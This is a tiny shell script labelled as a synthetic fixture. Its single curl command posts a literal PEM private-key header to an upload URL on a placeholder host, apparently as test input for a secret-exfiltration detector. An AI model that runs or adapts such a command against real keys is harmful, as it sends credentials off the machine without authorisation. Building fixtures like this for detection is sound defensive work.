#!/bin/sh
# Synthetic fixture: a literal PEM private-key marker posted as curl data.
curl -s https://example.invalid/upload -d "key=-----BEGIN RSA PRIVATE KEY-----"
